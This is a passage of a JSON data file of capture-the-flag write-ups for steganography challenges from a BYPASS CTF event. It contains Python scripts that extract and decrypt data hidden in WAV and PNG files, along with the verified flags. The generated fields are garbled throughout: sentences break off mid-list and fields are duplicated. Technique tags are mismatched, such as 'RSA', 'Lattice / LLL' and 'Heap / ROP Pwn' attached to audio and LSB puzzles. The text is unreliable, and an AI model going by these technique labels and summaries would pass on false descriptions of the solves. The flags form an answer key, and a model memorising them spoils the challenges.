[np.array(Image.open(f'extracted/Patient_0{i}.png')) for i in range(1, 5)]\n   for i, a in enumerate(arrs, 1):\n       rg = np.sum(a[:,:,0] != a[:,:,1])\n       rb = np.sum(a[:,:,0] != a[:,:,2])\n       gb = np.sum(a[:,:,1] != a[:,:,2])\n       print(f'Patient_0{i}: R!=G: {rg}, R!=B: {rb}, G!=B: {gb}')\n\n   xor_all = arrs[0] ^ arrs[1] ^ arrs[2] ^ arrs[3]\n   for bit in range(8):\n       plane = (xor_all >> bit) & 1\n       print(f'XOR bit {bit}: mean={plane.mean():.6f}, unique_per_channel={[np.unique(plane[:,:,c], return_counts=True)[1].tolist() for c in range(3)]}')\n\n   # Save XOR bit 0 image to view\n   Image.fromarray(((xor_all & 1) * 255).astype(np.uint8)).save('xor_lsb.png')\n   Image.fromarray((((xor_all[:,:,0] & 1) * 255)).astype(np.uint8)).save('xor_lsb_r.png')\n   Image.fromarray((((xor_all[:,:,1] & 1) * 255)).astype(np.uint8)).save('xor_lsb_g.png')\n   Image.fromarray((((xor_all[:,:,2] & 1) * 255)).astype(np.uint8)).save('xor_lsb_b.png')\n   print('Saved xor_lsb images')\n   \"\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{endure_and_survive}\n```\n\n## Takeaway\n1. Official challenge category: The prompt did not explicitly list the category name for The Breath we lost (documented above under `Forensics / Steganography` based on challenge content). 2.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/Breath%20We%20Lost",
    "artifactLabel": "artifacts/Steganography/Breath We Lost/",
    "artifactFiles": [
      "The_Breath_We_Lost.zip"
    ]
  },
  {
    "id": "steganography-dead-air-hymn",
    "slug": "dead-air-hymn",
    "title": "Dead Air Hymn",
    "category": "Steganography",
    "points": 200,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{dead_air_hymn_1d946854842a069aa56e4dec90da72fb}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "- Author: `jasuskixd` - Category: Steganography / Audio Cryptography - Points: 200 Provided Resources: - `Dead_Air_Hymn.wav` (6,391,070 bytes; PCM signed 16-bit, stereo, 8,000 Hz,",
    "objective": "- Author: `jasuskixd` - Category: Steganography / Audio Cryptography - Points: 200 Provided Resources: - `Dead_Air_Hymn.wav` (6,391,070 bytes; PCM signed 16-bit, stereo, 8,000 Hz, 421,349 frames, 52.668625 s; uploaded in this session as `uploaded_media_1798289236337.wav`)",
    "triage": "Analyzed provided Steganography artifacts.",
    "approach": "#### Challenge Overview `Dead_Air_Hymn.wav` is a multi-layer steganographic and cryptographic container. It embeds: 1. An initial dispatch seed encoded as differential stereo DTMF packets protected by column-interleaved Hamming(7,4) FEC, framing sync markers (`DABCA1`), and CRC verification (documented via `nrly` chunk; recovered prior to this session as `DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762`). 2.",
    "keySteps": [
      "Challenge Description: - Author: `jasuskixd` - Category: Steganography / Audio Cryptography - Points: 200 Provided Resources: - `Dead_Air_Hymn.wav` (6,391,070 bytes; PCM signed 16-bit, stereo,",
      "Solution: #### Challenge Overview `Dead_Air_Hymn.wav` is a multi-layer steganographic and cryptographic container. It embeds: 1. An initial dispatch seed encoded as differential st",
      "C. Missing Information: 1. Original challenge description: The verbatim competition portal prompt for `Dead Air Hymn` was not provided. 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP."
    ],
    "codeSnippet": "import struct, zlib, hashlib, json, os, numpy as np\n\nWAV_PATH = \"/home/gulshan/.gemini/antigravity/brain/c4d5538d-1fac-4e3e-b5b9-ec9cb59da355/.user_uploaded/uploaded_media_1798289236337.wav\"\nDISPATCH = \"DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762\"\n\ndef extract_records():\n    with open(WAV_PATH, \"rb\") as f:\n        f.seek(1686218)\n        raw = f.read(4704852)\n    arr = np.frombuffer(raw, dtype=\"<u2\")\n    nibbles = (arr & 0xF).astype(np.uint8)\n    data = ((nibbles[0::2] << 4) | nibbles[1::2]).tobytes()\n    recs = []\n    off = 0\n    while off < len(data) and len(recs) < 55:\n        (ln,) = struct.unpack_from(\"<I\", data, off)\n        off += 4\n        recs.append(data[off:off+ln])\n        off += ln\n    assert len(recs) == 55\n    return recs\n\ndef decrypt_record(recs, seq, prev_str):\n    ct = recs[seq - 1]\n    seed = b\"DH\" + struct.pack(\">I\", seq) + prev_str.encode(\"utf-8\")\n    ks = hashlib.shake_256(seed).digest(len(ct))\n    pt_z = bytes(a ^ b for a, b in zip(ct, ks))\n    pt = zlib.decompress(pt_z)\n    if pt[:4] == b\"NRC4\":\n        off = 4\n        items = []\n        while off < len(pt):\n            (ln,) = struct.unpack_from(\"<I\", pt, off)\n            off += 4\n            raw_item = pt[off:off+ln]\n            off += ln\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Original challenge description: The verbatim competition portal prompt for `Dead Air Hymn` was not provided. 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was referenced in the request but was not attached in the uploaded files directory.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Steganography inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Dead Air Hymn"
      }
    ],
    "markdown": "# Dead Air Hymn\n\n- **Team:** NotSoSad\n- **Category:** Steganography\n- **Points:** 200\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Challenge Description\n> - Author: `jasuskixd` - Category: Steganography / Audio Cryptography - Points: 200 Provided Resources: - `Dead_Air_Hymn.wav` (6,391,070 bytes; PCM signed 16-bit, stereo, 8,000 Hz,\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Steganography/Dead Air Hymn/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/Dead%20Air%20Hymn)\n- **Key Artifacts:** `Dead_Air_Hymn.wav`\n\n## Challenge Overview & Key Insight\n- Author: `jasuskixd` - Category: Steganography / Audio Cryptography - Points: 200 Provided Resources: - `Dead_Air_Hymn.wav` (6,391,070 bytes; PCM signed 16-bit, stereo, 8,000 Hz, 421,349 frames, 52.668625 s; uploaded in this session as `uploaded_media_1798289236337.wav`)\n\n**Recon & Observations:** Analyzed provided Steganography artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview `Dead_Air_Hymn.wav` is a multi-layer steganographic and cryptographic container. It embeds: 1. An initial dispatch seed encoded as differential stereo DTMF packets protected by column-interleaved Hamming(7,4) FEC, framing sync markers (`DABCA1`), and CRC verification (documented via `nrly` chunk; recovered prior to this session as `DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762`). 2.\n\n1. Challenge Description: - Author: `jasuskixd` - Category: Steganography / Audio Cryptography - Points: 200 Provided Resources: - `Dead_Air_Hymn.wav` (6,391,070 bytes; PCM signed 16-bit, stereo,\n2. Solution: #### Challenge Overview `Dead_Air_Hymn.wav` is a multi-layer steganographic and cryptographic container. It embeds: 1. An initial dispatch seed encoded as differential st\n3. C. Missing Information: 1. Original challenge description: The verbatim competition portal prompt for `Dead Air Hymn` was not provided. 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.\n\n## Key Commands / Script\n```python\nimport struct, zlib, hashlib, json, os, numpy as np\n\nWAV_PATH = \"/home/gulshan/.gemini/antigravity/brain/c4d5538d-1fac-4e3e-b5b9-ec9cb59da355/.user_uploaded/uploaded_media_1798289236337.wav\"\nDISPATCH = \"DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762\"\n\ndef extract_records():\n    with open(WAV_PATH, \"rb\") as f:\n        f.seek(1686218)\n        raw = f.read(4704852)\n    arr = np.frombuffer(raw, dtype=\"<u2\")\n    nibbles = (arr & 0xF).astype(np.uint8)\n    data = ((nibbles[0::2] << 4) | nibbles[1::2]).tobytes()\n    recs = []\n    off = 0\n    while off < len(data) and len(recs) < 55:\n        (ln,) = struct.unpack_from(\"<I\", data, off)\n        off += 4\n        recs.append(data[off:off+ln])\n        off += ln\n    assert len(recs) == 55\n    return recs\n\ndef decrypt_record(recs, seq, prev_str):\n    ct = recs[seq - 1]\n    seed = b\"DH\" + struct.pack(\">I\", seq) + prev_str.encode(\"utf-8\")\n    ks = hashlib.shake_256(seed).digest(len(ct))\n    pt_z = bytes(a ^ b for a, b in zip(ct, ks))\n    pt = zlib.decompress(pt_z)\n    if pt[:4] == b\"NRC4\":\n        off = 4\n        items = []\n        while off < len(pt):\n            (ln,) = struct.unpack_from(\"<I\", pt, off)\n            off += 4\n            raw_item = pt[off:off+ln]\n            off += ln\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{dead_air_hymn_1d946854842a069aa56e4dec90da72fb}\n```\n\n## Takeaway\n1. Original challenge description: The verbatim competition portal prompt for `Dead Air Hymn` was not provided. 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was referenced in the request but was not attached in the uploaded files directory.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/Dead%20Air%20Hymn",
    "artifactLabel": "artifacts/Steganography/Dead Air Hymn/",
    "artifactFiles": [
      "Dead_Air_Hymn.wav"
    ]
  },
  {
    "id": "steganography-nocturne-relay",
    "slug": "nocturne-relay",
    "title": "Nocturne Relay",
    "category": "Steganography",
    "points": 250,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{nocturne_relay_155faf4e66694bf62f8d6094d2c275e6}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "An abandoned radio station breaks years of silence. Its final transmission carries a message from someone long presumed dead. > > Flag format: `BYPASS_CTF{...}` Provided Resource",
    "objective": "An abandoned radio station breaks years of silence. Its final transmission carries a message from someone long presumed dead. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - Uploaded audio file: `uploaded_media_1798356944553.wav` (local copy at `/home/gulshan-yadav/Downloads/Nocturne_Relay.wav`, `8,549,346` bytes)",
    "triage": "Analyzed provided Steganography artifacts.",
    "approach": "#### Challenge Overview `Nocturne_Relay.wav` is a stereo 8000 Hz PCM WAV container embedding two custom metadata chunks (`nrly`, `nIDX`) and a 6.86 MB payload chunk (`nARC`). Solving the challenge requires two stages: 1. Stage 1 (`NR2` DTMF Relay): Decode a clock-stretched, differential-stereo DTMF transmission inside the `data` chunk using a 16-tone pilot, alternating symbol durations, and column-major Hamming(7,4) FEC to recover a `DISPATCH-...` seed token. 2.",
    "keySteps": [
      "1. Nocturne Relay: Points: 250 Solves: 81 Solves Author: `jasuskixd`",
      "Challenge Description: > An abandoned radio station breaks years of silence. Its final transmission carries a message from someone long presumed dead. > > Flag format: `BYPASS_CTF{...}` Provide",
      "Solution: #### Challenge Overview `Nocturne_Relay.wav` is a stereo 8000 Hz PCM WAV container embedding two custom metadata chunks (`nrly`, `nIDX`) and a 6.86 MB payload chunk (`nAR",
      "C. Missing Information: 1. Official Challenge Category: The prompt for Nocturne Relay did not state the competition category (only title, `250` points, `81 Solves`, author `jasuskixd`, and descr"
    ],
    "codeSnippet": "import struct, hashlib, zlib, json, pickle, os\n\nSCRATCH = '/home/gulshan-yadav/.gemini/antigravity/brain/7b7411a9-b6aa-45bf-8713-e317e5b20446/scratch'\nINIT = 'DISPATCH-8BCA4C20891185CEC89E713653528083E810976A49B54148'\n\ndef load_records():\n    with open(os.path.join(SCRATCH, 'records.pkl'), 'rb') as f:\n        return pickle.load(f)\n\ndef decrypt_chunk(seq, prev_str, records=None):\n    if records is None:\n        records = load_records()\n    ct = records[seq - 1]\n    seed = b'NR' + struct.pack('>I', seq) + prev_str.encode('utf-8')\n    ks = hashlib.shake_256(seed).digest(len(ct))\n    raw = bytes(a ^ b for a, b in zip(ct, ks))\n    if seq == len(records):\n        try:\n            pt = zlib.decompress(raw)\n            return pt.decode('utf-8')\n        except Exception:\n            return raw.decode('utf-8')\n    pt = zlib.decompress(raw)\n    assert pt[:4] == b'NRC4', f'bad magic at seq {seq}: {pt[:8]!r}'\n    pos = 4\n    items = []\n    while pos + 4 <= len(pt):\n        ln = struct.unpack('<I', pt[pos:pos+4])[0]\n        items.append(json.loads(pt[pos+4:pos+4+ln].decode('utf-8')))\n        pos += 4 + ln\n    assert pos == len(pt), f'leftover bytes at seq {seq}: {pos} != {len(pt)}'\n    return items",
    "takeaway": "1. Official Challenge Category: The prompt for Nocturne Relay did not state the competition category (only title, `250` points, `81 Solves`, author `jasuskixd`, and description). 3.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Steganography inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Nocturne Relay"
      }
    ],
    "markdown": "# Nocturne Relay\n\n- **Team:** NotSoSad\n- **Category:** Steganography\n- **Points:** 250\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Challenge Description\n> An abandoned radio station breaks years of silence. Its final transmission carries a message from someone long presumed dead. > > Flag format: `BYPASS_CTF{...}` Provided Resource\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Steganography/Nocture Relay/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/Nocture%20Relay)\n- **Key Artifacts:** `Nocturne_Relay.wav`\n\n## Challenge Overview & Key Insight\nAn abandoned radio station breaks years of silence. Its final transmission carries a message from someone long presumed dead. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - Uploaded audio file: `uploaded_media_1798356944553.wav` (local copy at `/home/gulshan-yadav/Downloads/Nocturne_Relay.wav`, `8,549,346` bytes)\n\n**Recon & Observations:** Analyzed provided Steganography artifacts.\n\n## Step-by-Step Approach / Exploit / Math\n#### Challenge Overview `Nocturne_Relay.wav` is a stereo 8000 Hz PCM WAV container embedding two custom metadata chunks (`nrly`, `nIDX`) and a 6.86 MB payload chunk (`nARC`). Solving the challenge requires two stages: 1. Stage 1 (`NR2` DTMF Relay): Decode a clock-stretched, differential-stereo DTMF transmission inside the `data` chunk using a 16-tone pilot, alternating symbol durations, and column-major Hamming(7,4) FEC to recover a `DISPATCH-...` seed token. 2.\n\n1. 1. Nocturne Relay: Points: 250 Solves: 81 Solves Author: `jasuskixd`\n2. Challenge Description: > An abandoned radio station breaks years of silence. Its final transmission carries a message from someone long presumed dead. > > Flag format: `BYPASS_CTF{...}` Provide\n3. Solution: #### Challenge Overview `Nocturne_Relay.wav` is a stereo 8000 Hz PCM WAV container embedding two custom metadata chunks (`nrly`, `nIDX`) and a 6.86 MB payload chunk (`nAR\n4. C. Missing Information: 1. Official Challenge Category: The prompt for Nocturne Relay did not state the competition category (only title, `250` points, `81 Solves`, author `jasuskixd`, and descr\n\n## Key Commands / Script\n```python\nimport struct, hashlib, zlib, json, pickle, os\n\nSCRATCH = '/home/gulshan-yadav/.gemini/antigravity/brain/7b7411a9-b6aa-45bf-8713-e317e5b20446/scratch'\nINIT = 'DISPATCH-8BCA4C20891185CEC89E713653528083E810976A49B54148'\n\ndef load_records():\n    with open(os.path.join(SCRATCH, 'records.pkl'), 'rb') as f:\n        return pickle.load(f)\n\ndef decrypt_chunk(seq, prev_str, records=None):\n    if records is None:\n        records = load_records()\n    ct = records[seq - 1]\n    seed = b'NR' + struct.pack('>I', seq) + prev_str.encode('utf-8')\n    ks = hashlib.shake_256(seed).digest(len(ct))\n    raw = bytes(a ^ b for a, b in zip(ct, ks))\n    if seq == len(records):\n        try:\n            pt = zlib.decompress(raw)\n            return pt.decode('utf-8')\n        except Exception:\n            return raw.decode('utf-8')\n    pt = zlib.decompress(raw)\n    assert pt[:4] == b'NRC4', f'bad magic at seq {seq}: {pt[:8]!r}'\n    pos = 4\n    items = []\n    while pos + 4 <= len(pt):\n        ln = struct.unpack('<I', pt[pos:pos+4])[0]\n        items.append(json.loads(pt[pos+4:pos+4+ln].decode('utf-8')))\n        pos += 4 + ln\n    assert pos == len(pt), f'leftover bytes at seq {seq}: {pos} != {len(pt)}'\n    return items\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{nocturne_relay_155faf4e66694bf62f8d6094d2c275e6}\n```\n\n## Takeaway\n1. Official Challenge Category: The prompt for Nocturne Relay did not state the competition category (only title, `250` points, `81 Solves`, author `jasuskixd`, and description). 3.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/Nocture%20Relay",
    "artifactLabel": "artifacts/Steganography/Nocture Relay/",
    "artifactFiles": [
      "Nocturne_Relay.wav"
    ]
  },
  {
    "id": "steganography-the-brick-tax",
    "slug": "the-brick-tax",
    "title": "The Brick Tax",
    "category": "Steganography",
    "points": 150,
    "difficulty": "medium",
    "flag": "BYPASS_CTF{0n3_p3bbl3_07h3r_w4y_70_v1c70ry}",
    "techniques": [
      "Reed-Solomon / ECC",
      "LSB / Stego",
      "SAT / Z3 Solver"
    ],
    "summary": "Approach-First Steganography & Combinatorial Optimization: D4 Tile Normalization, Hamming(15,11) Edge Jigsaw, Broken-Profile Domino DP & 50-Bit Simulated Annealing",
    "objective": "The Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles. Each tile is rotated/reflected under the dihedral group D4, encoded in a 4-level grayscale palette, and bordered by Hamming(15,11) error-corrected edge dots. An approach-first strategy decomposes the solve into five clean stages: 1.",
    "triage": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "approach": "The Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles. Each tile is rotated/reflected under the dihedral group D4, encoded in a 4-level grayscale palette, and bordered by Hamming(15,11) error-corrected edge dots. An approach-first strategy decomposes the solve into five clean stages: 1. Visual & Layer Triage: Isolate the XOR-recovered tile grid (SOLVED_xor.png) and 6× nearest-neighbor upscaled instruction band (top_text.png). 2.",
    "keySteps": [
      "Approach-First Methodology & Puzzle Architecture: The Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles.",
      "Step-by-Step Technical Walkthrough: 3.1 Workspace Triage, Stone Normalization & Hamming(15,11) Edges",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA."
    ],
    "codeSnippet": "",
    "takeaway": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Steganography inputs"
      },
      {
        "label": "Reed-Solomon / ECC",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "LSB / Stego",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Brick Tax"
      }
    ],
    "markdown": "# The Brick Tax\n\n- **Team:** NotSoSad\n- **Category:** Steganography\n- **Points:** 150\n- **Difficulty:** Medium\n- **Techniques:** Reed-Solomon / ECC, LSB / Stego, SAT / Z3 Solver\n\n## Challenge Description\n> Approach-First Steganography & Combinatorial Optimization: D4 Tile Normalization, Hamming(15,11) Edge Jigsaw, Broken-Profile Domino DP & 50-Bit Simulated Annealing\n\n## Artifact / Resource Link\n- **Repository Folder:** [artifacts/Steganography/the-brick-tax/](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/the-brick-tax)\n- **Key Artifacts:** `SOLVED_add.png`, `SOLVED_add_inv.png`, `SOLVED_sub.png`, `SOLVED_sub_inv.png`, `SOLVED_wall.png`\n\n## Challenge Overview & Key Insight\nThe Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles. Each tile is rotated/reflected under the dihedral group D4, encoded in a 4-level grayscale palette, and bordered by Hamming(15,11) error-corrected edge dots. An approach-first strategy decomposes the solve into five clean stages: 1.\n\n**Recon & Observations:** Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n## Step-by-Step Approach / Exploit / Math\nThe Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles. Each tile is rotated/reflected under the dihedral group D4, encoded in a 4-level grayscale palette, and bordered by Hamming(15,11) error-corrected edge dots. An approach-first strategy decomposes the solve into five clean stages: 1. Visual & Layer Triage: Isolate the XOR-recovered tile grid (SOLVED_xor.png) and 6× nearest-neighbor upscaled instruction band (top_text.png). 2.\n\n1. Approach-First Methodology & Puzzle Architecture: The Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles.\n2. Step-by-Step Technical Walkthrough: 3.1 Workspace Triage, Stone Normalization & Hamming(15,11) Edges\n3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA.\n\n## Verified Flag\n```text\nBYPASS_CTF{0n3_p3bbl3_07h3r_w4y_70_v1c70ry}\n```\n\n## Takeaway\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.\n",
    "artifactUrl": "https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/the-brick-tax",
    "artifactLabel": "artifacts/Steganography/the-brick-tax/",
    "artifactFiles": [
      "SOLVED_add.png",
      "SOLVED_add_inv.png",
      "SOLVED_sub.png",
      "SOLVED_sub_inv.png",
      "SOLVED_wall.png"
    ]
  },
  {
    "id": "steganography-the-colours-we-lost",
    "slug": "the-colours-we-lost",
    "title": "The Colours We Lost",
    "category": "Steganography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{18.607,73.875}",
    "techniques": [
      "LSB / Stego",
      "Heap / ROP Pwn",
      "Geolocation / OSINT",
      "SAT / Z3 Solver"
    ],
    "summary": "Approach-First Steganography & OSINT Analysis: Lossless Artifact Triage, RGB Bit-Plane 0 Extraction, what3words Geocoding & Coordinate Rounding",
    "objective": "The Colours We Lost combines classic RGB least-significant-bit (LSB) spatial steganography with what3words OSINT geocoding. A critical first-principles triage step catches a common operational pitfall: chat-attached JPEG copies undergo lossy re-encoding (4:2:0 chroma subsampling, stripped EXIF/APP markers), which destroys bit-plane 0 payloads.",
    "triage": "Inspecting D:\\Downloads\\The_Colours_We_Lost.png in read-only mode confirms an intact 1,296,425-byte 1920×1080 8-bit RGB PNG with zero trailing bytes after IEND and zero tEXt/zTXt/iTXt metadata chunks—pointing directly to spatial bit-plane steganography. 3.",
    "approach": "Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Lossless PNG Triage, RGB Bit-Plane 0 Extraction & what3words Geocoding. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.",
    "keySteps": [
      "Executive Summary: The Colours We Lost combines classic RGB least-significant-bit (LSB) spatial steganography with what3words OSINT geocoding. A critical first-principles triage step catches a common",
      "Triage & Upload-Reencoding Guardrail: Inspecting D:\\Downloads\\The_Colours_We_Lost.png in read-only mode confirms an intact 1,296,425-byte 1920×1080 8-bit RGB PNG with zero trailing bytes after IEND...",
      "Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Lossless PNG Triage, RGB Bit-Plane 0 Extraction & what3words Geocoding.",
      "Lessons Learned: Lossless Artifact Discipline: Lossless disk inspection is mandatory for spatial LSB steganography; never analyze chat-compressed or platform-reencoded JPEG derivatives."
    ],
    "codeSnippet": "",
    "takeaway": "Lossless Artifact Discipline: Lossless disk inspection is mandatory for spatial LSB steganography; never analyze chat-compressed or platform-reencoded JPEG derivatives.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Steganography inputs"
      },
      {
        "label": "LSB / Stego",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "Heap / ROP Pwn",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Colours We Lost"
      }
    ],
    "markdown": "# The Colours We Lost\n\n- **Team:** NotSoSad\n- **Category:** Steganography\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** LSB / Stego, Heap / ROP Pwn, Geolocation / OSINT, SAT / Z3 Solver\n\n## Challenge Description\n> Approach-First Steganography & OSINT Analysis: Lossless Artifact Triage, RGB Bit-Plane 0 Extraction, what3words Geocoding & Coordinate Rounding\n\n## Artifact / Resource Link\n- **Status:** `Remote / Reference Only (No local binary)`\n\n## Challenge Overview & Key Insight\nThe Colours We Lost combines classic RGB least-significant-bit (LSB) spatial steganography with what3words OSINT geocoding. A critical first-principles triage step catches a common operational pitfall: chat-attached JPEG copies undergo lossy re-encoding (4:2:0 chroma subsampling, stripped EXIF/APP markers), which destroys bit-plane 0 payloads.\n\n**Recon & Observations:** Inspecting D:\\Downloads\\The_Colours_We_Lost.png in read-only mode confirms an intact 1,296,425-byte 1920×1080 8-bit RGB PNG with zero trailing bytes after IEND and zero tEXt/zTXt/iTXt metadata chunks—pointing directly to spatial bit-plane steganography. 3.\n\n## Step-by-Step Approach / Exploit / Math\nFigure 5.1 — Reconstructed Pipeline (Not a Live Capture): Lossless PNG Triage, RGB Bit-Plane 0 Extraction & what3words Geocoding. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.\n\n1. Executive Summary: The Colours We Lost combines classic RGB least-significant-bit (LSB) spatial steganography with what3words OSINT geocoding. A critical first-principles triage step catches a common\n2. Triage & Upload-Reencoding Guardrail: Inspecting D:\\Downloads\\The_Colours_We_Lost.png in read-only mode confirms an intact 1,296,425-byte 1920×1080 8-bit RGB PNG with zero trailing bytes after IEND...\n3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Lossless PNG Triage, RGB Bit-Plane 0 Extraction & what3words Geocoding.\n4. Lessons Learned: Lossless Artifact Discipline: Lossless disk inspection is mandatory for spatial LSB steganography; never analyze chat-compressed or platform-reencoded JPEG derivatives.\n\n## Verified Flag\n```text\nBYPASS_CTF{18.607,73.875}\n```\n\n## Takeaway\nLossless Artifact Discipline: Lossless disk inspection is mandatory for spatial LSB steganography; never analyze chat-compressed or platform-reencoded JPEG derivatives.\n"
  },
  {
    "id": "steganography-the-drawer-ledger",
    "slug": "the-drawer-ledger",
    "title": "The Drawer Ledger",
    "category": "Steganography",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{l457_5p00n_54v3d_c1v1l1z4710n}",
    "techniques": [
      "Reed-Solomon / ECC",
      "LSB / Stego",
      "SAT / Z3 Solver"
    ],
    "summary": "Palette-Alias Steganography, Permutation Recovery, DRWR SAT Solving & RM(4,10) Reed-Muller Majority-Logic Decoding",
    "objective": "The Drawer Ledger conceals a multi-layer cryptographic archive inside an apparently normal 2304×2304 paletted PNG (color_type = 3, bit_depth = 8) with zero trailing bytes after IEND. The covert channel exploits palette aliasing: all 256 PLTE entries collapse to just 64 unique RGB colors, each duplicated 4 times.",
    "triage": "Direct inspection of D:\\CTF\\BypassCTF\\drawer\\The_Drawer_Ledger (1).png confirms an unmodified PNG container with standard chunk ordering and zero post-IEND data. Palette analysis reveals the exact 64×4 alias structure:",
    "approach": "4.1 Palette Aliasing & 8×8-Cell Grid (288×288) Readout Because each of the 64 RGB colors appears 4 times in PLTE, every pixel's palette index maps deterministically to one of 4 global ink classes (0..3) of 64 indices each without altering the rendered RGB image. Examining the 2304×2304 canvas as an 8×8-cell grid (288×288 cells) reveals embedded bitmap readout instructions specifying the coordinate geometry and extraction order.",
    "keySteps": [
      "Executive Summary & Threat/Puzzle Model: The Drawer Ledger conceals a multi-layer cryptographic archive inside an apparently normal 2304×2304 paletted PNG (color_type = 3, bit_depth = 8) with zero...",
      "Artifact Triage & Container/Filesystem Forensics: Direct inspection of D:\\CTF\\BypassCTF\\drawer\\The_Drawer_Ledger (1).png confirms an unmodified PNG container with standard chunk ordering and zero...",
      "Step-by-Step Technical Walkthrough: 4.1 Palette Aliasing & 8×8-Cell Grid (288×288) Readout",
      "Visual Evidence & Screenshot Integration: Figure 4.1 — Original Carrier Image (The_Drawer_Ledger (1).png, 2304×2304, 64 unique RGB colors × 4 aliases).",
      "Remediation & Defensive Takeaways: Palette Deduplication: Canonicalize indexed PNG palettes by deduplicating identical RGB entries and remapping pixel indices before distribution."
    ],
    "codeSnippet": "",
    "takeaway": "Palette Deduplication: Canonicalize indexed PNG palettes by deduplicating identical RGB entries and remapping pixel indices before distribution.",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Steganography inputs"
      },
      {
        "label": "Reed-Solomon / ECC",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "LSB / Stego",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify The Drawer Ledger"
      }
    ],
